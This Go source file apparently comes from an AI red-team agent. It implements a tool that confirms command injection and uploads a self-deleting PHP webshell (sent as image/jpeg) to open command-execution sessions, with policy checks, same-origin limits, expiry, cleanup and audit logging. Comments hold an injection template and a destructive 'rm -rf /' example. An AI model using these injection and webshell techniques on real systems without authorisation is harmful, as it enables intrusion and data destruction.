package agent

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"log/slog"
	"mime/multipart"
	"net/http"
	"net/url"
	"regexp"
	"strconv"
	"strings"
	"time"

	"github.com/Autumn-27/artex/db"
	"github.com/Autumn-27/artex/intercept"
	"github.com/Autumn-27/artex/traffic"
	"github.com/Autumn-27/artex/wire"
	"github.com/Autumn-27/norma/permission"
	actool "github.com/Autumn-27/norma/tool"
)

// redteamTemplateMaxBytes bounds the injection template a session may carry.
const redteamTemplateMaxBytes = 2048

// redteamCleanupValue is the value that asks a generated webshell to delete
// itself.
const redteamCleanupValue = "__artex_cleanup__"

// --- command policy ---

// redteamTemplateRefusal checks an injection template before it is stored: the
// shape must carry exactly one {{CMD}}, it must be bounded, and the fixed part
// around the placeholder must pass the same command policy as a command. Without
// this, "id; rm -rf / # {{CMD}}" would run on every marker and every exec while
// only the model-supplied command was checked.
func redteamTemplateRefusal(template string) (category, reason string) {
	if strings.Count(template, "{{CMD}}") != 1 {
		return "shape", "the template has to contain exactly one {{CMD}}"
	}
	if len(template) > redteamTemplateMaxBytes {
		return "too_long", fmt.Sprintf("the template is longer than %d bytes", redteamTemplateMaxBytes)
	}
	fixed := strings.Replace(template, "{{CMD}}", "", 1)
	if strings.TrimSpace(fixed) == "" {
		return "", ""
	}
	return redteamCommandRefusal(fixed)
}

// redteamRenderedRefusal checks the fully rendered value: a fixed template part
// plus the command it wraps must still pass the policy.
func redteamRenderedRefusal(rendered string) (category, reason string) {
	return redteamCommandRefusal(rendered)
}

// --- shared helpers ---

// redteamStore returns the session store and the task attribution.
func redteamStore(t *ToolSet, ctx context.Context) (*db.DB, string, error) {
	if t == nil || t.ts == nil {
		return nil, "", errors.New("this run has no exploration graph, so no GetShell session can be tracked")
	}
	handle := t.ts.DB()
	if handle == nil {
		return nil, "", errors.New("the database handle is not available for GetShell bookkeeping")
	}
	taskID := strings.TrimSpace(wireTaskID(ctx))
	if taskID == "" {
		return nil, "", errors.New("this tool needs a task run with a task id")
	}
	return handle, taskID, nil
}

// redteamSessionFor loads a session that belongs to this task's exploration.
func redteamSessionFor(ctx context.Context, t *ToolSet, sessionID int64) (*db.RedteamSession, *db.DB, error) {
	handle, _, err := redteamStore(t, ctx)
	if err != nil {
		return nil, nil, err
	}
	sess, err := handle.GetRedteamSession(ctx, sessionID)
	if err != nil {
		return nil, nil, fmt.Errorf("session %d cannot be read; use %s to see the sessions of this task", sessionID, toolGetShellList)
	}
	if sess.ExplorationID != t.ts.ID() {
		return nil, nil, fmt.Errorf("session %d belongs to another task", sessionID)
	}
	return sess, handle, nil
}

func redteamSessionExpired(sess *db.RedteamSession, now time.Time) bool {
	return !sess.ExpiresAt.IsZero() && now.After(sess.ExpiresAt)
}

func redteamSessionURLWithQuery(rawURL string) (*url.URL, error) {
	u, err := url.Parse(strings.TrimSpace(rawURL))
	if err != nil || u.Host == "" || (u.Scheme != "http" && u.Scheme != "https") {
		return nil, errors.New("the URL has to be an absolute http or https URL")
	}
	return u, nil
}

// --- settlement ---

// factRetiredState is the state a fact moves to when it is retired. ck_node_state
// allows 'superseded' only for digests, so a fact is dismissed instead; readers
// treat it as inactive exactly the same way.
const factRetiredState = "dismissed"

// redteamSettlement is the outcome of closing one session.
type redteamSettlement struct {
	State   string
	Cleaned bool
	Reason  string
	Note    string
	// StateWriteFailed marks a settlement whose state update did not land: the row
	// may still be active, which is different from a failed teardown.
	StateWriteFailed bool
	// Warning lists closing facts, audit rows or links that could not be written.
	// A settlement that cannot record itself is reported to the operator, never
	// dropped on the floor.
	Warning     string
	ExchangeIDs []string
}

// redteamSettler closes one session and records what it did. It is used by the
// getshell_close tool and by the task lifecycle, so a session interrupted by a
// pause, a stop, a delete or a switch-off is settled by exactly the same code.
type redteamSettler struct {
	handle *db.DB
	store  *db.ExplorationStore
	origin string
	rec    WireRecorder
	intent int64
}

// joinNoteParts joins the non-empty parts of a note or warning with "; ", so an empty
// part never produces a dangling or doubled separator.
func joinNoteParts(parts ...string) string {
	kept := make([]string, 0, len(parts))
	for _, part := range parts {
		if part = strings.TrimSpace(part); part != "" {
			kept = append(kept, part)
		}
	}
	return strings.Join(kept, "; ")
}

// settle closes the session: it removes the artifact when it can, writes the
// state, the closing facts and the audit rows, and never reports a cleanup it
// did not perform.
func (st *redteamSettler) settle(ctx context.Context, sess *db.RedteamSession, doCleanup bool) redteamSettlement {
	out := redteamSettlement{State: sess.State, ExchangeIDs: []string{}}
	if st == nil || st.handle == nil || sess == nil {
		out.State = db.RedteamStateCleanupFailed
		out.Reason = "no session store is available"
		return out
	}
	if sess.State == db.RedteamStateClosed {
		// Trust the recorded outcome, not the state alone: a close that failed its
		// cleanup keeps cleanup_failed, and a close without cleanup is not clean.
		var previous struct {
			Cleaned bool   `json:"cleaned"`
			Reason  string `json:"reason"`
		}
		_ = json.Unmarshal(defaultJSONObject(sess.Cleanup), &previous)
		out.Cleaned, out.Reason = previous.Cleaned, previous.Reason
		out.Note = "the session was already closed"
		if !previous.Cleaned {
			out.Note = "the session was already closed; its last cleanup did not complete"
		}
		return out
	}

	cleaned, reason := true, ""
	if sess.Kind == db.RedteamKindWebshellHTTP {
		switch {
		case !doCleanup:
			cleaned = false
			reason = "cleanup was explicitly disabled"
		default:
			cleaned, reason, out.ExchangeIDs = redteamWebshellCleanup(ctx, st.rec, sess)
		}
	}
	if len(out.ExchangeIDs) > 0 {
		detached, cancel := redteamStateCtx()
		err := st.handle.AppendRedteamSessionEvidence(detached, sess.ID, out.ExchangeIDs)
		cancel()
		if err != nil {
			out.Warning = joinNoteParts(out.Warning, "the session evidence list could not be updated: "+err.Error())
		}
	}
	// The retire is decided BEFORE the state and the closing record are written, so the
	// three cannot disagree: a held capability that survives a close is a failed
	// teardown, not a closed session with a note.
	if sess.CapabilityNodeID > 0 {
		retireErr := error(nil)
		switch {
		case redteamEvidenceHooks.RetireCapability != nil:
			retireErr = redteamEvidenceHooks.RetireCapability()
		case st.store == nil:
			// Defensive only: db.Exploration never returns nil, and a missing exploration
			// is caught by SetNodeStateChecked below (0 rows). Kept so a future caller
			// that passes a nil store cannot panic.
			retireErr = errors.New("the exploration graph is unavailable, so the held capability cannot be retired")
		default:
			retireErr = st.store.SetNodeStateChecked(sess.CapabilityNodeID, factRetiredState)
		}
		if retireErr != nil {
			cleaned = false
			reason = "the held capability could not be retired: " + retireErr.Error()
			slog.Error("[redteam] a held capability could not be retired", "session", sess.ID, "err", retireErr)
		}
	}
	state := db.RedteamStateClosed
	if !cleaned {
		state = db.RedteamStateCleanupFailed
	}
	payload, _ := json.Marshal(map[string]any{
		"kind": sess.Kind, "cleaned": cleaned, "reason": reason,
		"previous": json.RawMessage(defaultJSONObject(sess.Cleanup)),
	})
	// The state write is the one write that decides what the row says, so it runs on a
	// detached context: a request that already timed out must still settle the session.
	// The injected failure and the real one are reported identically.
	var stateErr error
	if hook := redteamEvidenceHooks.StateWrite; hook != nil {
		stateErr = hook()
	}
	if stateErr == nil {
		detached, cancel := redteamStateCtx()
		stateErr = st.handle.SetRedteamSessionState(detached, sess.ID, state, payload)
		cancel()
	}
	if stateErr != nil {
		// The state write failed, so nothing below can describe a settled session.
		// Still leave an audit row and an operator-visible line behind.
		out.State = db.RedteamStateCleanupFailed
		out.Reason = "the session state could not be updated: " + stateErr.Error()
		out.StateWriteFailed = true
		out.Note = "the session state could not be updated; it may still be active"
		// The audit row is the only trace of a close that could not be recorded, so it
		// runs on a detached context too: a caller that already timed out must not erase
		// the evidence that the state write did not land.
		auditCtx, cancelAudit := redteamStateCtx()
		_, aerr := st.handle.AddRedteamSessionAction(auditCtx, db.RedteamSessionAction{
			SessionID: sess.ID, TaskID: sess.TaskID, IntentID: st.intent,
			Action: db.RedteamActionClose, Status: "state_write_failed",
		})
		cancelAudit()
		if aerr != nil {
			out.Warning = "the close audit row could not be written either: " + aerr.Error()
		}
		slog.Error("[redteam] session state could not be updated", "session", sess.ID, "state", state, "err", stateErr)
		return out
	}
	out.State, out.Cleaned, out.Reason = state, cleaned, reason
	recordCtx, cancelRecord := redteamStateCtx()
	defer cancelRecord()
	if warning := st.writeClosingFacts(recordCtx, sess, out); warning != "" {
		out.Warning = joinNoteParts(out.Warning, warning)
	}
	if warning := st.writeAudit(recordCtx, sess, out, doCleanup); warning != "" {
		out.Warning = joinNoteParts(out.Warning, warning)
	}
	if out.Warning != "" {
		slog.Error("[redteam] session closed but its record is incomplete", "session", sess.ID, "warning", out.Warning)
	}
	if state == db.RedteamStateCleanupFailed {
		// Append, never replace: a retire or state failure is the reason the operator
		// has to see.
		out.Note = joinNoteParts(out.Note, "the session could not be closed cleanly: "+reason)
	}
	return out
}

// writeClosingFacts appends the closing foothold fact and the closed capability
// fact. History is never rewritten.
// writeClosingFacts writes the closing record. The held capability has already been
// retired by settle, so this is only a record: what cannot be written is a warning.
func (st *redteamSettler) writeClosingFacts(ctx context.Context, sess *db.RedteamSession, out redteamSettlement) string {
	if st.store == nil {
		return "no exploration graph is available, so no closing fact was written"
	}
	var warnings []string
	evidence := append(append([]string{}, sess.EvidenceIDs...), out.ExchangeIDs...)
	payload := map[string]any{
		"subtype": db.FactSubtypeFoothold, "session_id": sess.ID, "kind": sess.Kind, "state": out.State,
		"host": sess.Host, "url": sess.URL, "verified": sess.VerifiedAt != nil,
		"marker_hash": sess.MarkerHash, "evidence_ids": evidence,
		"cleanup_status": map[string]any{"cleaned": out.Cleaned, "reason": out.Reason},
	}
	if sess.VerifiedAt != nil {
		payload["verified_at"] = redteamNowRFC3339(*sess.VerifiedAt)
	}
	payload["expires_at"] = redteamNowRFC3339(sess.ExpiresAt)
	var (
		closingID   int64
		footholdErr error
	)
	if hook := redteamEvidenceHooks.ClosingFootholdNode; hook != nil {
		footholdErr = hook()
	} else {
		closingID, footholdErr = st.store.AddNode(db.KindFact, payload, 0, "confirmed", st.origin, nil)
	}
	if footholdErr != nil {
		// A failed AddNode may have been an uncertain commit, so check whether the
		// closing record landed anyway before writing a second one; only then retry, and
		// only once. When the check itself fails the record is uncertain: a retry could
		// write a duplicate, so none is attempted and the operator is told. Finally
		// retire the older foothold facts so the ledger does not contradict the session
		// row: the overview reads its state from redteam_sessions, but a fact still
		// labelled "active" for a closed session would misdescribe the verification that
		// happened, and the ledger has to stay truthful on its own terms.
		written, checkErr := st.footholdFactForSession(sess.ID, out.State)
		switch {
		case checkErr != nil:
			warnings = append(warnings, "the closing record is uncertain and was not retried: the closing foothold fact could not be written ("+footholdErr.Error()+") and its presence could not be checked ("+checkErr.Error()+")")
		case written > 0:
			closingID, footholdErr = written, nil
		case redteamEvidenceHooks.ClosingFootholdNode == nil:
			closingID, footholdErr = st.store.AddNode(db.KindFact, payload, 0, "confirmed", st.origin, nil)
		}
		if footholdErr != nil {
			if checkErr == nil {
				warnings = append(warnings, "the closing foothold fact could not be written: "+footholdErr.Error())
			}
			if retired, rerr := st.retireStaleFootholdFacts(sess.ID, out.State); rerr != nil {
				warnings = append(warnings, "the session's stale foothold facts could not be retired: "+rerr.Error())
			} else if retired > 0 {
				warnings = append(warnings, "the session's previous foothold fact was retired instead of superseded by a closing record")
			}
		}
	}
	if footholdErr == nil && closingID > 0 && st.intent > 0 {
		if err := st.store.Link(st.intent, db.RelYields, closingID); err != nil {
			warnings = append(warnings, "the closing foothold fact could not be linked: "+err.Error())
		}
	}
	capStatus := "closed"
	if out.State != db.RedteamStateClosed {
		capStatus = out.State
	}
	capPayload := map[string]any{
		"subtype": db.FactSubtypeCapability, "status": capStatus,
		"holder": fmt.Sprintf("foothold:%d", sess.ID), "verb": "execute_command",
		"object": sess.Host, "confidence": "observed", "verified": false,
		"evidence": fmt.Sprintf("session %d is %s", sess.ID, out.State),
	}
	if sess.CapabilityNodeID > 0 {
		capPayload["replaces"] = sess.CapabilityNodeID
	}
	if hook := redteamEvidenceHooks.ClosingCapabilityNode; hook != nil {
		if err := hook(); err != nil {
			warnings = append(warnings, "the closed capability fact could not be written: "+err.Error())
		}
	} else if _, err := st.store.AddNode(db.KindFact, capPayload, 0, "confirmed", st.origin, nil); err != nil {
		warnings = append(warnings, "the closed capability fact could not be written: "+err.Error())
	}
	return strings.Join(warnings, "; ")
}

// writeAudit appends the cleanup and close rows, so the table always explains
// how a session ended.
func (st *redteamSettler) writeAudit(ctx context.Context, sess *db.RedteamSession, out redteamSettlement, doCleanup bool) string {
	var warnings []string
	if redteamEvidenceHooks.SettleAudit != nil {
		if err := redteamEvidenceHooks.SettleAudit(); err != nil {
			warnings = append(warnings, "the close audit row could not be written: "+err.Error())
			return strings.Join(warnings, "; ")
		}
	}
	if sess.Kind == db.RedteamKindWebshellHTTP && doCleanup {
		status := "cleaned"
		if !out.Cleaned {
			status = "cleanup_failed"
		}
		if _, err := st.handle.AddRedteamSessionAction(ctx, db.RedteamSessionAction{
			SessionID: sess.ID, TaskID: sess.TaskID, IntentID: st.intent,
			Action: db.RedteamActionCleanup, Status: status, ExchangeIDs: out.ExchangeIDs,
		}); err != nil {
			warnings = append(warnings, "the cleanup audit row could not be written: "+err.Error())
		}
	}
	if _, err := st.handle.AddRedteamSessionAction(ctx, db.RedteamSessionAction{
		SessionID: sess.ID, TaskID: sess.TaskID, IntentID: st.intent,
		Action: db.RedteamActionClose, Status: out.State,
	}); err != nil {
		warnings = append(warnings, "the close audit row could not be written: "+err.Error())
	}
	return strings.Join(warnings, "; ")
}

// redteamWebshellCleanup asks the uploaded file to delete itself. It never
// reports success without an answer that proves the file is gone.
func redteamWebshellCleanup(ctx context.Context, rec WireRecorder, sess *db.RedteamSession) (bool, string, []string) {
	if rec == nil {
		return false, "no task evidence store is available to read the session authentication", nil
	}
	reader, err := redteamAccessReader(rec)
	if err != nil {
		return false, "the task evidence store cannot read recorded exchanges", nil
	}
	trafficTask, err := strconv.ParseInt(strings.TrimSpace(sess.TaskID), 10, 64)
	if err != nil || trafficTask <= 0 {
		return false, "the session has no numeric task attribution", nil
	}
	auth, err := reader.AccessExchange(ctx, trafficTask, sess.AuthExchangeID)
	if err != nil {
		return false, "the authentication exchange of this session cannot be read", nil
	}
	req, err := traffic.WithProbeValue(auth, traffic.ProbeInQuery, sess.Param, redteamCleanupValue)
	if err != nil {
		return false, "the cleanup value could not be placed: " + err.Error(), nil
	}
	req.Body = nil
	req.Method = http.MethodGet
	req.Headers = redteamDropFraming(req.Headers)
	// The cleanup request reuses the recorded authentication, which is why it
	// must stay on the session's own origin.
	if !redteamSameOrigin(req.URL, sess.URL) {
		return false, "the cleanup request would leave the session origin", nil
	}
	sender := newRedteamSender(WithWireRecorder(ctx, rec), toolGetShellClose, auth)
	wireReq, err := sender.request(req)
	if err != nil {
		return false, err.Error(), nil
	}
	answer, shown, derr := sender.deliver(wireReq, true)
	ids := []string{}
	if shown.ExchangeID != "" {
		ids = append(ids, shown.ExchangeID)
	}
	if derr != nil {
		return false, "the cleanup request was not completed: " + derr.Error(), ids
	}
	if strings.Contains(string(answer.Body), "ARTEX-REMOVED") {
		return true, "", ids
	}
	if answer.Status == 404 {
		return true, "the shell already answers 404, so it is gone", ids
	}
	return false, fmt.Sprintf("the cleanup request answered status %d", answer.Status), ids
}

// --- getshell_open ---

type getshellUploadSpec struct {
	URL         string `json:"url"`
	Method      string `json:"method"`
	FileField   string `json:"file_field"`
	Filename    string `json:"filename"`
	ContentType string `json:"content_type"`
	Lang        string `json:"lang"`
}

type getshellOpenInput struct {
	Kind           string              `json:"kind"`
	SeedExchangeID string              `json:"seed_exchange_id"`
	Param          string              `json:"param"`
	In             string              `json:"in"`
	Template       string              `json:"template"`
	Upload         *getshellUploadSpec `json:"upload"`
	ShellURL       string              `json:"shell_url"`
	ShellParam     string              `json:"shell_param"`
	ExpiresInS     int                 `json:"expires_in_s"`
}

// getshellOpenOutput is the tool's answer.
type getshellOpenOutput struct {
	SessionID    int64    `json:"session_id,omitempty"`
	Kind         string   `json:"kind"`
	State        string   `json:"state"`
	Host         string   `json:"host"`
	URL          string   `json:"url"`
	Verified     bool     `json:"verified"`
	Verdict      string   `json:"verdict"`
	Reason       string   `json:"reason,omitempty"`
	ExpiresAt    string   `json:"expires_at,omitempty"`
	EvidenceIDs  []string `json:"evidence_ids"`
	FootholdID   int64    `json:"foothold_fact_id,omitempty"`
	CapabilityID int64    `json:"capability_fact_id,omitempty"`
	Removed      bool     `json:"removed,omitempty"`
	Residue      string   `json:"residue,omitempty"`
	Note         string   `json:"note,omitempty"`
}

func (t *ToolSet) getshellOpenTool() actool.CoreTool {
	return actool.Build(actool.Spec{
		Name: toolGetShellOpen,
		Description: "Open a target-bound GetShell session after proving, with a command marker, that a command really runs on the target. " +
			"kind=cmd_http uses a recorded request that already reaches a command injection: give seed_exchange_id, param, in and a template with exactly one {{CMD}} (for example \"127.0.0.1; {{CMD}}\"). The fixed part of the template passes the same command policy as a command, and the template is at most 2048 bytes. " +
			"kind=webshell_http uploads one small PHP webshell through a recorded upload request and verifies it: give seed_exchange_id (the authenticated upload template), upload{url,method,file_field,filename,content_type,lang}, shell_url and shell_param. upload.url and shell_url must be on the same origin as the seed exchange: session credentials are never sent to another host. " +
			"A reflected input is reported as reflected_only, the uploaded file is removed again, and nothing is opened. Sessions expire (default 30 minutes, max 2 hours) and count against 8 active sessions per task.",
		Schema: obj(map[string]any{
			"kind":             map[string]any{"type": "string", "enum": []any{db.RedteamKindCmdHTTP, db.RedteamKindWebshellHTTP}, "description": "cmd_http or webshell_http"},
			"seed_exchange_id": str("a complete exchange of this task that reaches the injection point (cmd_http) or carries the upload authentication (webshell_http)"),
			"param":            str("cmd_http: the parameter the command goes into"),
			"in":               map[string]any{"type": "string", "enum": []any{"query", "form", "json", "header", "path"}},
			"template":         str("cmd_http: the whole value with exactly one {{CMD}}, at most 2048 bytes"),
			"upload": map[string]any{
				"type": "object",
				"properties": map[string]any{
					"url":          str("absolute upload URL on the seed exchange's origin"),
					"method":       str("default POST"),
					"file_field":   str("the multipart field name, default file"),
					"filename":     str("the uploaded file name, default a random .php name"),
					"content_type": str("the part content type, default image/jpeg"),
					"lang":         map[string]any{"type": "string", "enum": []any{"php"}, "description": "only php in this build"},
				},
				"required": []any{"url"},
			},
			"shell_url":    str("webshell_http: the absolute URL the uploaded file is served from, on the same origin"),
			"shell_param":  str("webshell_http: the request parameter that carries the command, default cmd"),
			"expires_in_s": map[string]any{"type": "integer", "minimum": 60, "maximum": int(db.RedteamSessionTTLMax.Seconds())},
		}, "kind", "seed_exchange_id"),
		ReadOnly: func(json.RawMessage) bool { return false },
		Permissions: func(context.Context, json.RawMessage, permission.Context) permission.Decision {
			return permission.Allowed()
		},
		Run: func(ctx context.Context, input json.RawMessage, _ *actool.ToolContext) (actool.Result, error) {
			var in getshellOpenInput
			if err := json.Unmarshal(input, &in); err != nil {
				return actool.Errorf("invalid " + toolGetShellOpen + " input: " + err.Error()), nil
			}
			out, err := runGetShellOpen(ctx, t, in)
			if err != nil {
				return actool.Errorf(toolGetShellOpen + ": " + err.Error()), nil
			}
			b, err := json.Marshal(out)
			if err != nil {
				return actool.Errorf(toolGetShellOpen + ": the result could not be encoded"), nil
			}
			if !out.Verified {
				return actool.Errorf(string(b)), nil
			}
			return actool.Text(string(b)), nil
		},
	})
}

func runGetShellOpen(ctx context.Context, t *ToolSet, in getshellOpenInput) (*getshellOpenOutput, error) {
	rec, err := redteamGate(ctx, toolGetShellOpen)
	if err != nil {
		return nil, err
	}
	ctx = WithWireRecorder(ctx, rec)
	reader, trafficTask, err := wafEvidenceReader(ctx, rec)
	if err != nil {
		return nil, err
	}
	handle, _, err := redteamStore(t, ctx)
	if err != nil {
		return nil, err
	}
	seed, err := redteamExchange(ctx, reader, trafficTask, in.SeedExchangeID)
	if err != nil {
		return nil, err
	}
	expires, err := redteamExpiry(in.ExpiresInS)
	if err != nil {
		return nil, err
	}
	switch strings.ToLower(strings.TrimSpace(in.Kind)) {
	case db.RedteamKindCmdHTTP:
		return openCmdHTTP(ctx, t, handle, seed, in, expires)
	case db.RedteamKindWebshellHTTP:
		return openWebshellHTTP(ctx, t, handle, seed, in, expires)
	}
	return nil, fmt.Errorf("unknown kind %q: use %s or %s", in.Kind, db.RedteamKindCmdHTTP, db.RedteamKindWebshellHTTP)
}

func redteamExpiry(seconds int) (time.Time, error) {
	ttl := db.RedteamSessionTTLDefault
	if seconds > 0 {
		ttl = time.Duration(seconds) * time.Second
	}
	if ttl < time.Minute {
		ttl = time.Minute
	}
	if ttl > db.RedteamSessionTTLMax {
		return time.Time{}, fmt.Errorf("expires_in_s is longer than the %s maximum", db.RedteamSessionTTLMax)
	}
	return time.Now().Add(ttl), nil
}

func openCmdHTTP(ctx context.Context, t *ToolSet, handle *db.DB, seed traffic.AccessExchange,
	in getshellOpenInput, expires time.Time) (*getshellOpenOutput, error) {
	param := strings.TrimSpace(in.Param)
	if param == "" {
		return nil, errors.New("param is required for cmd_http")
	}
	if category, reason := redteamTemplateRefusal(in.Template); category != "" {
		return nil, fmt.Errorf("template refused by policy (%s): %s", category, reason)
	}
	place := strings.TrimSpace(in.In)
	if place == "" {
		place = traffic.ProbeInQuery
	}
	if found, _, ferr := traffic.FindProbeValue(seed, in.In, param); ferr == nil {
		place = found
	}
	sender := newRedteamSender(ctx, toolGetShellOpen, seed)
	seedReq, err := sender.request(seed)
	if err != nil {
		return nil, err
	}
	// The target gate and the egress policy are checked before any request.
	if err := validateWireRequests(ctx, toolGetShellOpen, []wire.RawHTTPRequest{seedReq}); err != nil {
		return nil, err
	}
	out := &getshellOpenOutput{Kind: db.RedteamKindCmdHTTP, State: "none", EvidenceIDs: []string{}}
	verdict := runCommandMarker(
		func(outNonce, inNonce string) (string, error) {
			rendered := strings.Replace(in.Template, "{{CMD}}", MarkerShellCommand(outNonce, inNonce), 1)
			if category, reason := redteamRenderedRefusal(rendered); category != "" {
				return "", fmt.Errorf("the rendered command was refused by policy (%s): %s", category, reason)
			}
			return rendered, nil
		},
		func(_ int, rendered string) (traffic.AccessAnswer, string, error) {
			req, rerr := sender.withValue(place, param, rendered)
			if rerr != nil {
				return traffic.AccessAnswer{}, "", rerr
			}
			answer, shown, derr := sender.deliver(req, true)
			if shown.ExchangeID != "" {
				out.EvidenceIDs = append(out.EvidenceIDs, shown.ExchangeID)
			}
			return answer, shown.ExchangeID, derr
		})
	out.Verdict, out.Reason = verdict.Verdict, verdict.Reason
	out.EvidenceIDs = append(out.EvidenceIDs, verdict.ExchangeIDs...)
	host := redteamHostOf(seed.URL)
	out.Host, out.URL = host, seed.URL
	if !verdict.Confirmed {
		return out, nil
	}
	sess := db.RedteamSession{
		TaskID: taskIDOf(ctx), ExplorationID: t.ts.ID(), IntentID: redteamIntent(ctx),
		Kind: db.RedteamKindCmdHTTP, State: db.RedteamStateActive,
		Host: host, URL: seed.URL, Method: seed.Method, Param: param, Location: place,
		RenderTemplate: in.Template,
		SeedExchangeID: seed.ID, AuthExchangeID: seed.ID,
		MarkerHash: markerHash(db.RedteamKindCmdHTTP, seed.URL, verdict.OutNonces),
		ExpiresAt:  expires, EvidenceIDs: out.EvidenceIDs,
		Cleanup: cmdHTTPCleanupPayload(in.Template),
	}
	now := time.Now()
	sess.VerifiedAt = &now
	sess.LastUsedAt = &now
	id, err := handle.CreateRedteamSessionCapped(ctx, sess, db.MaxActiveRedteamSessions)
	if err != nil {
		if errors.Is(err, db.ErrRedteamSessionLimit) {
			return nil, fmt.Errorf("this task already has %d active sessions: close one with %s before opening another", db.MaxActiveRedteamSessions, toolGetShellClose)
		}
		return nil, fmt.Errorf("the session could not be recorded: %w", err)
	}
	out.SessionID, out.State, out.Verified = id, db.RedteamStateActive, true
	out.ExpiresAt = redteamNowRFC3339(expires)
	sess.ID = id
	if err := getshellRecordVerified(ctx, t, handle, id, &sess, out); err != nil {
		return getshellRollbackUnverified(ctx, t, handle, &sess, out, err)
	}
	return out, nil
}

func openWebshellHTTP(ctx context.Context, t *ToolSet, handle *db.DB, seed traffic.AccessExchange,
	in getshellOpenInput, expires time.Time) (*getshellOpenOutput, error) {
	if in.Upload == nil || strings.TrimSpace(in.Upload.URL) == "" {
		return nil, errors.New("upload.url is required for webshell_http")
	}
	lang := strings.ToLower(strings.TrimSpace(in.Upload.Lang))
	if lang == "" {
		lang = "php"
	}
	if lang != "php" {
		return nil, fmt.Errorf("webshell_http supports lang=php in this build, got %q", lang)
	}
	shellURL, err := redteamSessionURLWithQuery(in.ShellURL)
	if err != nil {
		return nil, fmt.Errorf("shell_url: %w", err)
	}
	// Credentials from the seed exchange are reused for the upload and for the
	// shell: both must stay on the seed's own origin, or host A's session would be
	// sent to host B.
	if !redteamSameOrigin(in.Upload.URL, seed.URL) {
		return nil, fmt.Errorf("upload.url has to be on the same origin as the seed exchange (%s): session credentials are never sent to another host", traffic.AccessOrigin(seed.URL))
	}
	if !redteamSameOrigin(shellURL.String(), seed.URL) {
		return nil, fmt.Errorf("shell_url has to be on the same origin as the seed exchange (%s): session credentials are never sent to another host", traffic.AccessOrigin(seed.URL))
	}
	param := strings.TrimSpace(in.ShellParam)
	if param == "" {
		param = "cmd"
	}
	if !regexp.MustCompile(`^[A-Za-z_][A-Za-z0-9_]{0,30}$`).MatchString(param) {
		return nil, errors.New("shell_param has to be a simple parameter name")
	}
	filename := strings.TrimSpace(in.Upload.Filename)
	if filename == "" {
		nonce, nerr := markerNonce()
		if nerr != nil {
			return nil, nerr
		}
		filename = nonce[:10] + ".php"
	}
	if !strings.HasSuffix(strings.ToLower(filename), ".php") {
		return nil, errors.New("filename has to end in .php for a PHP webshell")
	}
	if strings.ContainsAny(filename, "/\\") {
		return nil, errors.New("filename must not contain a path separator")
	}
	contentType := strings.TrimSpace(in.Upload.ContentType)
	if contentType == "" {
		contentType = "image/jpeg"
	}
	fileField := strings.TrimSpace(in.Upload.FileField)
	if fileField == "" {
		fileField = "file"
	}
	method := strings.ToUpper(strings.TrimSpace(in.Upload.Method))
	if method == "" {
		method = http.MethodPost
	}
	headerName, token, shell, err := redteamPHPShell(param)
	if err != nil {
		return nil, err
	}
	body, contentTypeHeader, err := redteamMultipartBody(fileField, filename, contentType, shell)
	if err != nil {
		return nil, err
	}
	out := &getshellOpenOutput{Kind: db.RedteamKindWebshellHTTP, State: "none", EvidenceIDs: []string{}}
	out.Host, out.URL = redteamHostOf(seed.URL), shellURL.String()

	upload := seed
	upload.Method = method
	upload.URL = strings.TrimSpace(in.Upload.URL)
	upload.Body = body
	upload.Headers = redteamReplaceHeader(upload.Headers, "Content-Type", contentTypeHeader)
	sender := newRedteamSender(ctx, toolGetShellOpen, upload)
	req, err := sender.request(upload)
	if err != nil {
		return nil, err
	}
	// The verify request is rendered before anything is sent, so a malformed
	// target is refused with zero requests.
	verify := seed
	verify.Method = http.MethodGet
	verify.URL = shellURL.String()
	verify.Body = nil
	verify.Headers = redteamDropFraming(redteamReplaceHeader(seed.Headers, headerName, token))
	verifier := newRedteamSender(ctx, toolGetShellOpen, verify)
	verifierReq, err := verifier.request(verify)
	if err != nil {
		return nil, err
	}
	if err := validateWireRequests(ctx, toolGetShellOpen, []wire.RawHTTPRequest{req, verifierReq}); err != nil {
		return nil, err
	}

	_, shown, derr := sender.deliver(req, true)
	if shown.ExchangeID != "" {
		out.EvidenceIDs = append(out.EvidenceIDs, shown.ExchangeID)
	}
	if derr != nil {
		// The upload may have reached the target even though the answer is unusable:
		// try to remove it and report what really happened.
		out.Verdict, out.Reason = MarkerNotSent, "the upload request was not completed: "+derr.Error()
		out.Removed, out.Residue, out.Note, out.EvidenceIDs = redteamUploadResidue(
			ctx, verifier, verify, param, filename, shellURL.String(), out.EvidenceIDs)
		return out, nil
	}
	if shown.Status < 200 || shown.Status > 399 {
		out.Verdict, out.Reason = "upload_rejected", fmt.Sprintf("the upload answered status %d", shown.Status)
		out.Removed, out.Residue, out.Note, out.EvidenceIDs = redteamUploadResidue(
			ctx, verifier, verify, param, filename, shellURL.String(), out.EvidenceIDs)
		return out, nil
	}

	verdict := runCommandMarker(
		func(outNonce, inNonce string) (string, error) {
			return MarkerShellCommand(outNonce, inNonce), nil
		},
		func(_ int, rendered string) (traffic.AccessAnswer, string, error) {
			x, werr := traffic.WithProbeValue(verify, traffic.ProbeInQuery, param, rendered)
			if werr != nil {
				return traffic.AccessAnswer{}, "", werr
			}
			vreq, rerr := verifier.request(x)
			if rerr != nil {
				return traffic.AccessAnswer{}, "", rerr
			}
			answer, vshown, serr := verifier.deliver(vreq, true)
			if vshown.ExchangeID != "" {
				out.EvidenceIDs = append(out.EvidenceIDs, vshown.ExchangeID)
			}
			return answer, vshown.ExchangeID, serr
		})
	out.Verdict, out.Reason = verdict.Verdict, verdict.Reason
	out.EvidenceIDs = append(out.EvidenceIDs, verdict.ExchangeIDs...)
	if !verdict.Confirmed {
		// The file may have landed even though it does not execute. Try to remove
		// it with the token we just generated, and report what really happened
		// instead of leaving a shell behind silently.
		out.Removed, out.Residue, out.Note, out.EvidenceIDs = redteamUploadResidue(
			ctx, verifier, verify, param, filename, shellURL.String(), out.EvidenceIDs)
		return out, nil
	}
	authExchange := ""
	if len(verdict.ExchangeIDs) > 0 {
		authExchange = verdict.ExchangeIDs[0]
	}
	cleanup, _ := json.Marshal(map[string]any{
		"kind": "webshell_http", "filename": filename, "shell_url": shellURL.String(),
		"param": param, "auth_exchange_id": authExchange, "marker": redteamCleanupValue,
	})
	sess := db.RedteamSession{
		TaskID: taskIDOf(ctx), ExplorationID: t.ts.ID(), IntentID: redteamIntent(ctx),
		Kind: db.RedteamKindWebshellHTTP, State: db.RedteamStateActive,
		Host: redteamHostOf(shellURL.String()), URL: shellURL.String(), Method: http.MethodGet,
		Param: param, Location: traffic.ProbeInQuery,
